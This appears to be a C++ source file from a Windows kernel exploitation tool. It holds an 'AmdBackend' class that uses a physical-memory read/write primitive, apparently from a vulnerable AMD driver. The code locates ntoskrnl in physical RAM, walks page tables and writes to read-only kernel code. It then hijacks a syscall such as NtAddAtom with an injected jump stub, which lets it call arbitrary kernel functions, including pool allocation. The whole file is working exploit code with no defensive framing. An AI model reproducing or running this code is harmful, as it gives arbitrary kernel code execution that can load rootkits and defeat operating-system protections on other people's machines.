                           ( unsigned ) ( ( const IMAGE_NT_HEADERS64* ) ( header + d->e_lfanew ) )->FileHeader.Machine,
                           ( unsigned ) ( ( const IMAGE_NT_HEADERS64* ) ( header + d->e_lfanew ) )->FileHeader.NumberOfSections,
                           ( unsigned ) img2,
                           ( unsigned ) sub2 );
                log( msg, logCtx );
            }

            return true;
        };

        if ( !ramRanges_.empty( ) || QueryPhysicalRanges( ) )
        {
            const uint64_t scanCeiling = 0x200000000ULL;

            for ( const auto& range : ramRanges_ )
            {
                uint64_t start = ( range.first + 0xFFF ) & ~0xFFFULL;
                if ( start < 0x100000 )
                    start = 0x100000;
                uint64_t end = range.first + range.second;
                if ( end > scanCeiling )
                    end = scanCeiling;

                for ( uint64_t pa = start; pa + 0x1000 <= end && !found; pa += 0x1000 )
                    checkPage( pa );

                if ( found || readFails >= 200000 )
                    break;

            }
        }
        else
        {
            if ( log )
                log( "RAM map unavailable - falling back to linear sweep", logCtx );

            for ( uint64_t pa = 0x100000; pa < 0x10000000000ULL && readFails < 200000 && !found; pa += 0x1000 )
            {
                uint16_t mz = 0;
                if ( !PhysRead( pa, &mz, 2 ) )
                {
                    ++readFails;
                    continue;
                }
                if ( mz != 0x5A4D )
                    continue;

                ++checked;
                uint8_t header[ 0x100 ] = { };
                if ( !PhysRead( pa, header, 0x100 ) )
                    continue;

                bool matched = false;

                for ( const auto& sig : signatures )
                {
                    if ( memcmp( header, sig.data( ), 0x100 ) == 0 )
                    {
                        matched = true;
                        break;
                    }
                }

                if ( matched )
                {
                    match = pa;
                    found = true;

                    if ( log )
                    {
                        char msg[ 160 ];
                        sprintf_s( msg, "ntoskrnl found via WinSxS signature at phys %llX (skew mode)",
                                   ( unsigned long long ) pa );
                        log( msg, logCtx );
                    }

                    break;
                }
            }
        }


        if ( !found && !ramRanges_.empty( ) )
        {
            if ( log )
                log( "kernel not in listed RAM - scanning unlisted gaps (below MMIO hole)", logCtx );

            const uint64_t gapFloor = 0x1000000;
            const uint64_t gapCeiling = 0xC0000000ULL;
            uint64_t cursor = gapFloor;
            uint64_t gapFails = 0;

            for ( const auto& range : ramRanges_ )
            {
                uint64_t rStart = range.first;
                uint64_t rEnd = range.first + range.second;

                if ( rEnd <= cursor )
                    continue;
                if ( rStart > gapCeiling )
                    break;

                if ( rStart > cursor )
                {
                    for ( uint64_t pa = cursor; pa + 0x1000 <= rStart && !found; pa += 0x1000 )
                    {
                        if ( !checkPage( pa ) )
                        {
                            ++gapFails;
                            if ( gapFails > 20000 )
                                break;
                        }
                    }
                }

                cursor = rEnd > cursor ? rEnd : cursor;

                if ( gapFails > 20000 )
                    break;
            }

            if ( gapFails <= 20000 )
            {
                for ( uint64_t pa = cursor; pa + 0x1000 <= gapCeiling && !found; pa += 0x1000 )
                {
                    if ( !checkPage( pa ) )
                    {
                        ++gapFails;
                        if ( gapFails > 20000 )
                            break;
                    }
                }
            }

            if ( log )
            {
                char msg[ 128 ];
                sprintf_s( msg, "gap scan done: %llu failed probes", ( unsigned long long ) gapFails );
                log( msg, logCtx );
            }
        }
        if ( !found && skewSeen )
        {
            found = true;
            match = skewMatch;
            ntoskrnlSkew_ = true;

            if ( log )
            {
                char msg[ 220 ];
                sprintf_s( msg,
                    "ntoskrnl identified structurally at phys %llX - header differs from disk "
                    "(pending Windows update?). Resolving exports from the running image.",
                    ( unsigned long long ) match );
                log( msg, logCtx );
            }
        }

        if ( !found && !ramRanges_.empty( ) && log )
        {
            char msg[ 200 ];
            sprintf_s( msg, "scan found no kernel image - biggest PE seen: img=%X sub=%u at %llX",
                       ( unsigned ) biggestImg,
                       ( unsigned ) biggestImgSub,
                       ( unsigned long long ) biggestImgPa );
            log( msg, logCtx );
        }

        if ( !found )
        {
            char msg[ 160 ];
            sprintf_s( msg, "ntoskrnl not found (%llu read fails, %llu MZ hits checked)",
                       ( unsigned long long ) readFails, ( unsigned long long ) checked );
            error = msg;
            return false;
        }

        if ( log )
        {
            char msg[ 160 ];
            sprintf_s( msg, "ntoskrnl PE found at phys %llX (%llu MZ hits, %llu fails)",
                       ( unsigned long long ) match,
                       ( unsigned long long ) checked,
                       ( unsigned long long ) readFails );
            log( msg, logCtx );
        }

        ntoskrnlPhys_ = match;

        const auto section = IMAGE_FIRST_SECTION( nt );
        for ( int i = 0; i < nt->FileHeader.NumberOfSections; ++i )
        {
            if ( strcmp( ( const char* ) section[ i ].Name, ".text" ) == 0 )
            {
                textRvaStart_ = section[ i ].VirtualAddress;
                textRvaEnd_ = textRvaStart_ + section[ i ].Misc.VirtualSize;
                break;
            }
        }

        return true;
    }

    uint64_t AmdBackend::TranslateLargePage( uint64_t kernelVa )
    {
        const uint64_t rva = kernelVa - ntoskrnlBase_;
        if ( rva < textRvaEnd_ )
        {
            return ntoskrnlPhys_ + ( rva & ~0x1FFFFFULL );
        }
        return 0;
    }

    uint64_t AmdBackend::FindFunctionPhysical( uint64_t kernelVa, const uint8_t* expectedBytes, uint16_t expectedLen )
    {
        return FindFunctionPhysicalByScan( kernelVa, expectedBytes, expectedLen );
    }

    uint64_t AmdBackend::WalkPageTables( uint64_t pml4Phys, uint64_t virtualAddress )
    {
        const uint64_t pml4Idx = ( virtualAddress >> 39 ) & 0x1FF;
        const uint64_t pdptIdx = ( virtualAddress >> 30 ) & 0x1FF;
        const uint64_t pdIdx   = ( virtualAddress >> 21 ) & 0x1FF;
        const uint64_t ptIdx   = ( virtualAddress >> 12 ) & 0x1FF;

        uint64_t entry = 0;
        if ( !PhysRead( pml4Phys + pml4Idx * 8, &entry, 8 ) || !( entry & 1 ) )
            return 0;

        const uint64_t pdptPhys = entry & 0x000FFFFFFFFFF000ULL;
        if ( !PhysRead( pdptPhys + pdptIdx * 8, &entry, 8 ) || !( entry & 1 ) )
            return 0;

        const uint64_t pdPhys = entry & 0x000FFFFFFFFFF000ULL;
        if ( !PhysRead( pdPhys + pdIdx * 8, &entry, 8 ) || !( entry & 1 ) )
            return 0;

        if ( entry & 0x80 )
        {
            return ( entry & 0x000FFFFFFFFFF000ULL ) + ( virtualAddress & 0x1FFFFF );
        }

        const uint64_t ptPhys = entry & 0x000FFFFFFFFFF000ULL;
        if ( !PhysRead( ptPhys + ptIdx * 8, &entry, 8 ) || !( entry & 1 ) )
            return 0;

        return ( entry & 0x000FFFFFFFFFF000ULL ) + ( virtualAddress & 0xFFF );
    }

    uint64_t AmdBackend::FindPml4FromAnchor( )
    {
        const uint64_t anchorVpn = ntoskrnlPhys_ >> 12;
        uint64_t entry = 0;
        const uint64_t scanLimit = 0x100000000ULL;
        uint64_t lastProgress = 0;

        for ( uint64_t page = 0x100000; page < scanLimit; page += 0x1000 )
        {
            if ( !PhysRead( page, &entry, 8 ) )
                continue;

            if ( ( entry & 0x000FFFFFFFFFF000ULL ) >> 12 != anchorVpn || !( entry & 1 ) )
                continue;

            for ( int pml4Idx = 0x1E0; pml4Idx < 0x200; ++pml4Idx )
            {
                uint64_t selfRef = 0;
                if ( PhysRead( page + pml4Idx * 8, &selfRef, 8 ) )
                {
                    const uint64_t selfPhys = selfRef & 0x000FFFFFFFFFF000ULL;
                    if ( selfPhys == page && ( selfRef & 1 ) )
                    {
                        const uint64_t checkPa = WalkPageTables( page, ntoskrnlBase_ );
                        if ( checkPa && ( checkPa & ~0xFFF ) == ( ntoskrnlPhys_ & ~0xFFF ) )
                        {
                            if ( log )
                            {
                                char msg[ 128 ];
                                sprintf_s( msg, "PML4 found at phys %llX (idx %d)",
                                           ( unsigned long long ) page, pml4Idx );
                                log( msg, logCtx );
                            }
                            return page;
                        }
                    }
                }
            }

            if ( log && page - lastProgress > 0x40000000 )
            {
                char msg[ 128 ];
                sprintf_s( msg, "PML4 scan: %llX / %llX",
                           ( unsigned long long ) page,
                           ( unsigned long long ) scanLimit );
                log( msg, logCtx );
                lastProgress = page;
            }
        }

        if ( log )
            log( "PML4 not found in 4GB - KPTI shadow tables likely", logCtx );
        return 0;
    }

    uint64_t AmdBackend::FindFunctionPhysicalByScan( uint64_t kernelVa, const uint8_t* expectedBytes, uint16_t expectedLen )
    {
        const uint64_t rva = kernelVa - ntoskrnlBase_;
        const uint16_t pageOffset = ( uint16_t ) ( rva & 0xFFF );

        uint8_t verify[ 32 ] = { };
        uint64_t readFails = 0;
        uint64_t matches = 0;

        if ( !candidatePages_.empty( ) && candidateBase_ == ntoskrnlBase_ )
        {
            if ( log )
                log( "FindFn: reusing cached candidates", logCtx );
            return candidatePages_[ 0 ];
        }

        candidatePages_.clear( );
        candidateBase_ = ntoskrnlBase_;

        const uint64_t direct = ntoskrnlPhys_ + rva;

        if ( log )
        {
            char msg[ 160 ];
            sprintf_s( msg, "FindFn: probing direct %llX (ntoskrnlPhys=%llX + RVA %llX)",
                       ( unsigned long long ) direct,
                       ( unsigned long long ) ntoskrnlPhys_,
                       ( unsigned long long ) rva );
            log( msg, logCtx );
        }

        uint8_t directVerify[ 32 ] = { };
        if ( PhysRead( direct, directVerify, expectedLen ) )
        {
            bool accept = false;

            if ( memcmp( directVerify, expectedBytes, expectedLen ) == 0 )
                accept = true;

            if ( !accept && ntoskrnlSkew_ )
            {
                const uint8_t b = directVerify[ 0 ];
                if ( b == 0x48 || b == 0x4C || b == 0x40 || b == 0x44 ||
                     b == 0x28 || b == 0x55 || b == 0x53 || b == 0x56 ||
                     b == 0x57 || b == 0x41 || b == 0x33 || b == 0xB8 )
                    accept = true;
            }

            if ( accept )
            {
                if ( log )
                {
                    char msg[ 160 ];
                    sprintf_s( msg, "FindFn: direct RVA-exact hit at %llX (ntoskrnlPhys + %llX)%s",
                               ( unsigned long long ) direct,
                               ( unsigned long long ) rva,
                               ntoskrnlSkew_ ? " [skew: prologue sanity only]" : "" );
                    log( msg, logCtx );
                }

                candidatePages_.push_back( direct );
                return direct;
            }
        }

        if ( log )
            log( "FindFn: direct probe missed - falling back to sweep", logCtx );

        bool aborted = false;

        const bool useRamMap = ForEachRamPage(
            [ & ] ( uint64_t page )
            {
                if ( aborted || matches >= 16 || readFails >= 200000 )
                    return;

                const uint64_t probe = page + pageOffset;
                if ( !PhysRead( probe, verify, expectedLen ) )
                {
                    ++readFails;
                    return;
                }
                if ( memcmp( verify, expectedBytes, expectedLen ) != 0 )
                    return;

                if ( log )
                {
                    char msg[ 160 ];
                    sprintf_s( msg, "FindFn: candidate %u at %llX (ntoskrnlPhys=%llX delta=%+lld)",
                               ( unsigned ) matches + 1,
                               ( unsigned long long ) probe,
                               ( unsigned long long ) ntoskrnlPhys_,
                               ( long long ) ( probe - ntoskrnlPhys_ ) );
                    log( msg, logCtx );
                }

                ++matches;
                candidatePages_.push_back( probe );

                if ( probe - ntoskrnlPhys_ == rva )
                    aborted = true;
            }, 0x100000 );

        if ( !useRamMap )
        {
            if ( log )
                log( "RAM map unavailable - falling back to linear sweep", logCtx );

            for ( uint64_t page = 0x100000; page < 0x400000000ULL && readFails < 200000; page += 0x1000 )
            {
                const uint64_t probe = page + pageOffset;
                if ( !PhysRead( probe, verify, expectedLen ) )
                {
                    ++readFails;
                    continue;
                }
                if ( memcmp( verify, expectedBytes, expectedLen ) != 0 )
                    continue;

                if ( log )
                {
                    char msg[ 160 ];
                    sprintf_s( msg, "FindFn: candidate %u at %llX (ntoskrnlPhys=%llX delta=%+lld)",
                               ( unsigned ) matches + 1,
                               ( unsigned long long ) probe,
                               ( unsigned long long ) ntoskrnlPhys_,
                               ( long long ) ( probe - ntoskrnlPhys_ ) );
                    log( msg, logCtx );
                }

                ++matches;
                candidatePages_.push_back( probe );

                if ( matches >= 16 )
                    break;

                if ( probe - ntoskrnlPhys_ == rva )
                    break;
            }
        }

        const int64_t wantedDelta = ( int64_t ) rva;
        std::sort( candidatePages_.begin( ), candidatePages_.end( ),
                   [ this, wantedDelta ] ( uint64_t a, uint64_t b )
                   {
                       const int64_t da = ( int64_t ) ( a - ntoskrnlPhys_ ) - wantedDelta;
                       const int64_t db = ( int64_t ) ( b - ntoskrnlPhys_ ) - wantedDelta;
                       return llabs( da ) < llabs( db );
                   } );

        if ( log )
        {
            char msg[ 128 ];
            sprintf_s( msg, "FindFn: %u candidate copies found (%llu read fails)",
                       ( unsigned ) matches,
                       ( unsigned long long ) readFails );
            log( msg, logCtx );
        }

        return matches > 0 ? candidatePages_[ 0 ] : 0;
    }

    bool AmdBackend::WriteToReadOnlyKernel( uint64_t kernelVa, const void* buffer, uint32_t size )
    {
        const uint64_t physical = TranslateLargePage( kernelVa );
        if ( !physical )
            return false;
        return PhysWrite( physical + ( kernelVa & 0x1FFFFF ), buffer, ( uint16_t ) size );
    }

    namespace
    {
        std::vector<uint8_t>& KernelFileCache( const std::string& moduleName )
        {
            static std::map<std::string, std::vector<uint8_t>> cache;
            auto& buf = cache[ moduleName ];
            if ( !buf.empty( ) )
                return buf;

            char sysDir[ MAX_PATH ] = { };
            GetSystemDirectoryA( sysDir, MAX_PATH );

            std::string lower = moduleName;
            for ( auto& c : lower )
                c = ( char ) tolower( ( unsigned char ) c );

            std::string candidates[ 2 ] = {
                std::string( sysDir ) + "\\" + moduleName,
                std::string( sysDir ) + "\\drivers\\" + moduleName
            };

            for ( int i = 0; i < 2; ++i )
            {
                if ( ReadFileAll( candidates[ i ], buf ) )
                    return buf;
                buf.clear( );
            }

            return buf;
        }
    }

    namespace
    {
        uint32_t RvaToFileOffset( const std::vector<uint8_t>& image, uint32_t rva )
        {
            if ( image.size( ) < sizeof( IMAGE_DOS_HEADER ) )
                return 0;

            const auto dos = ( const IMAGE_DOS_HEADER* ) image.data( );
            if ( dos->e_magic != IMAGE_DOS_SIGNATURE || ( uint32_t ) dos->e_lfanew + sizeof( IMAGE_NT_HEADERS64 ) > image.size( ) )
                return 0;

            const auto nt = ( const IMAGE_NT_HEADERS64* ) ( image.data( ) + dos->e_lfanew );
            const auto section = IMAGE_FIRST_SECTION( nt );

            for ( int i = 0; i < nt->FileHeader.NumberOfSections; ++i )
            {
                const uint32_t secStart = section[ i ].VirtualAddress;
                const uint32_t secEnd = secStart + section[ i ].SizeOfRawData;

                if ( rva >= secStart && rva < secEnd )
                    return section[ i ].PointerToRawData + ( rva - secStart );
            }

            if ( rva < nt->OptionalHeader.SizeOfHeaders )
                return rva;

            return 0;
        }
    }

    uint64_t AmdBackend::GetKernelModuleExport( uint64_t moduleBase,
                                                const std::string& moduleName,
                                                const std::string& functionName )
    {
        std::string lower = moduleName;
        for ( auto& c : lower )
            c = ( char ) tolower( ( unsigned char ) c );

        if ( ntoskrnlSkew_ && lower == "ntoskrnl.exe" && moduleBase == ntoskrnlBase_ )
        {
            uint64_t rva = 0;
            if ( ResolveInMemoryExportRva( functionName.c_str( ), rva ) )
                return ntoskrnlBase_ + rva;
            return 0;
        }

        auto& image = KernelFileCache( moduleName );
        if ( image.size( ) < sizeof( IMAGE_DOS_HEADER ) )
            return 0;

        const auto dos = ( const IMAGE_DOS_HEADER* ) image.data( );
        if ( dos->e_magic != IMAGE_DOS_SIGNATURE )
            return 0;
        if ( ( uint32_t ) dos->e_lfanew + sizeof( IMAGE_NT_HEADERS64 ) > image.size( ) )
            return 0;

        const auto nt = ( const IMAGE_NT_HEADERS64* ) ( image.data( ) + dos->e_lfanew );
        if ( nt->Signature != IMAGE_NT_SIGNATURE )
            return 0;

        const uint32_t exportRva = nt->OptionalHeader
            .DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ].VirtualAddress;
        const uint32_t exportSize = nt->OptionalHeader
            .DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ].Size;
        if ( !exportRva )
            return 0;

        const uint32_t exportOff = RvaToFileOffset( image, exportRva );
        if ( !exportOff || exportOff + 0x28 > image.size( ) )
            return 0;

        const uint8_t* exportDir = image.data( ) + exportOff;
        const uint32_t namesRva = *( const uint32_t* ) ( exportDir + 0x20 );
        const uint32_t ordinalsRva = *( const uint32_t* ) ( exportDir + 0x24 );
        const uint32_t functionsRva = *( const uint32_t* ) ( exportDir + 0x1C );
        const uint32_t count = *( const uint32_t* ) ( exportDir + 0x18 );

        const uint32_t namesOff = RvaToFileOffset( image, namesRva );
        const uint32_t ordinalsOff = RvaToFileOffset( image, ordinalsRva );
        const uint32_t functionsOff = RvaToFileOffset( image, functionsRva );
        if ( !namesOff || !ordinalsOff || !functionsOff )
            return 0;

        for ( uint32_t i = 0; i < count; ++i )
        {
            const uint32_t nameRva = *( const uint32_t* ) ( image.data( ) + namesOff + i * 4 );
            const uint32_t nameOff = RvaToFileOffset( image, nameRva );
            if ( !nameOff || nameOff >= image.size( ) )
                continue;

            const char* name = ( const char* ) ( image.data( ) + nameOff );
            if ( name >= ( const char* ) image.data( ) + image.size( ) )
                continue;

            if ( strcmp( name, functionName.c_str( ) ) == 0 )
            {
                const uint16_t ordinal = *( const uint16_t* ) ( image.data( ) + ordinalsOff + i * 2 );
                const uint32_t rva = *( const uint32_t* ) ( image.data( ) + functionsOff + ordinal * 4 );
                if ( rva >= exportRva && rva < exportRva + exportSize )
                    return 0;
                return moduleBase + rva;
            }
        }
        return 0;
    }

    bool AmdBackend::CallKernelFunction( uint64_t* outResult,
                                         uint64_t kernelFunction,
                                         uint64_t a1,
                                         uint64_t a2,
                                         uint64_t a3 )
    {
        if ( !kernelFunction )
            return false;

        HMODULE ntdll = GetModuleHandleA( "ntdll.dll" );
        if ( !ntdll )
            return false;

        if ( ntoskrnlPhys_ == 0 )
        {
            std::string bootError;
            if ( !BootstrapNtoskrnlPhysical( bootError ) )
                return false;
        }

        const char* hijackNames[ ] =
        {
            "NtWaitHighEventPair",
            "NtSetLowEventPair",
            "NtSetLowWaitLowEventPair",
            "NtQueryDebugFilterState",
            "NtSetIntervalProfile",
            "NtCreateProfile",
            "NtDisplayString",
            "NtTraceControl",
            "NtRaiseHardError",
            "NtAddAtom"
        };

        const void* hijackUser = nullptr;
        uint64_t hijackKernel = 0;

        for ( const char* name : hijackNames )
        {
            const auto userStub = GetProcAddress( ntdll, name );

            if ( !userStub )
            {
                if ( log )
                {
                    char msg[ 128 ];
                    sprintf_s( msg, "hijack %s: no ntdll stub", name );
                    log( msg, logCtx );
                }
                continue;
            }

            const uint64_t kernelFn = GetKernelModuleExport(
                ntoskrnlBase_, "ntoskrnl.exe", name );

            if ( !kernelFn )
            {
                if ( log )
                {
                    char msg[ 128 ];
                    sprintf_s( msg, "hijack %s: no ntoskrnl export", name );
                    log( msg, logCtx );
                }
                continue;
            }

            hijackUser = userStub;
            hijackKernel = kernelFn;

            if ( log )
            {
                char msg[ 160 ];
                sprintf_s( msg, "CallKernelFn: hijack target %s kernel VA=%llX",
                           name,
                           ( unsigned long long ) kernelFn );
                log( msg, logCtx );
            }
            break;
        }

        if ( !hijackUser || !hijackKernel )
        {
            if ( log )
                log( "CallKernelFn: no hijack target resolved", logCtx );
            return false;
        }

        if ( log )
            log( "CallKernelFn: stage - fetching kernel image", logCtx );

        auto& ntoskrnlImage = KernelFileCache( "ntoskrnl.exe" );
        if ( ntoskrnlImage.empty( ) )
            return false;

        if ( log )
            log( "CallKernelFn: stage - parsing expected bytes", logCtx );

        const auto dos = ( const IMAGE_DOS_HEADER* ) ntoskrnlImage.data( );
        const auto ntHdr = ( const IMAGE_NT_HEADERS64* ) ( ntoskrnlImage.data( ) + dos->e_lfanew );
        const uint64_t hijackRva = hijackKernel - ntoskrnlBase_;

        uint8_t expected[ 16 ] = { };
        const uint32_t hijackOff = RvaToFileOffset( ntoskrnlImage, ( uint32_t ) hijackRva );
        if ( !hijackOff || hijackOff + sizeof( expected ) > ntoskrnlImage.size( ) )
            return false;
        memcpy( expected, ntoskrnlImage.data( ) + hijackOff, sizeof( expected ) );

        if ( log )
            log( "CallKernelFn: stage - locating physical copy", logCtx );

        const uint64_t hijackPhys = FindFunctionPhysical( hijackKernel,
                                                          expected, sizeof( expected ) );
        if ( !hijackPhys )
        {
            if ( log )
                log( "cannot locate hijack target in physical memory", logCtx );
            return false;
        }

        SYSTEM_INFO sysInfo = { };
        GetSystemInfo( &sysInfo );
        const DWORD coreCount = sysInfo.dwNumberOfProcessors;

        using Fn3 = uint64_t( __stdcall* )( uint64_t, uint64_t, uint64_t );
        const auto fn = ( Fn3 ) hijackUser;

        const DWORD_PTR originalAffinity = SetThreadAffinityMask(
            GetCurrentThread( ), (DWORD_PTR) 1 << 0 );

        for ( size_t cand = 0; cand < candidatePages_.size( ); ++cand )
        {
            const uint64_t targetPhys = candidatePages_[ cand ];

            uint8_t original[ 16 ] = { };
            if ( !PhysRead( targetPhys, original, 16 ) )
                continue;

            uint8_t inject[ 16 ] = { };
            inject[ 0 ] = 0x48;
            inject[ 1 ] = 0xB8;
            * ( uint64_t* ) ( inject + 2 ) = kernelFunction;
            inject[ 10 ] = 0xFF;
            inject[ 11 ] = 0xE0;

            uint64_t retVal = 0;
            bool executed = false;

            for ( DWORD tryCore = 1; tryCore < coreCount && tryCore < 8; ++tryCore )
            {
                const DWORD_PTR targetMask = (DWORD_PTR) 1 << tryCore;
                if ( !SetThreadAffinityMask( GetCurrentThread( ), targetMask ) )
                    continue;
                Sleep( 0 );

                if ( !PhysWrite( targetPhys, inject, 12 ) )
                    continue;

                uint8_t verify[ 16 ] = { };
                const bool patched = PhysRead( targetPhys, verify, 12 ) &&
                                     memcmp( verify, inject, 12 ) == 0;

                if ( patched )
                {
                    retVal = fn( a1, a2, a3 );
                    executed = true;
                }

                PhysWrite( targetPhys, original, 12 );

                if ( executed && retVal != 0xC000000D )
                    break;
            }

            if ( log )
            {
                char msg[ 200 ];
                sprintf_s( msg, "CallKernelFn: candidate %u phys=%llX retVal=%llX",
                           ( unsigned ) ( cand + 1 ),
                           ( unsigned long long ) targetPhys,
                           ( unsigned long long ) retVal );
                log( msg, logCtx );
            }

            if ( executed && retVal != 0xC000000D )
            {
                SetThreadAffinityMask( GetCurrentThread( ), originalAffinity );
                if ( outResult )
                    *outResult = retVal;
                return true;
            }
        }

        SetThreadAffinityMask( GetCurrentThread( ), originalAffinity );

        if ( log )
            log( "CallKernelFn: all candidates stale or unpatchable", logCtx );
        return false;
    }
    uint64_t AmdBackend::AllocatePool( uint32_t poolType, uint64_t size )
    {
        const uint64_t exAllocatePoolWithTag = GetKernelModuleExport(
            ntoskrnlBase_, "ntoskrnl.exe", "ExAllocatePoolWithTag" );

        if ( log )
        {
            char msg[ 160 ];
            sprintf_s( msg, "AllocatePool: ExAllocatePoolWithTag=%llX size=%llu",
                       ( unsigned long long ) exAllocatePoolWithTag,
                       ( unsigned long long ) size );
            log( msg, logCtx );
        }

        if ( !exAllocatePoolWithTag )
            return 0;

        uint64_t result = 0;
        const bool callOk = CallKernelFunction( &result, exAllocatePoolWithTag,
                                  ( uint64_t ) poolType,
                                  ( uint64_t ) size,
                                  'AmdT' );

        if ( log )
        {
            char msg[ 160 ];
            sprintf_s( msg, "AllocatePool: callOk=%d result=%llX",
                       callOk, ( unsigned long long ) result );
            log( msg, logCtx );
        }

        if ( !callOk )
            return 0;

        return result;
    }

    bool AmdBackend::FreePool( uint64_t address )
    {
        const uint64_t exFreePool = GetKernelModuleExport(
            ntoskrnlBase_, "ntoskrnl.exe", "ExFreePoolWithTag" );
        if ( !exFreePool )
            return false;

        uint64_t freeResult = 0;
        return CallKernelFunction( &freeResult, exFreePool, address, 'AmdT' );
    }
}
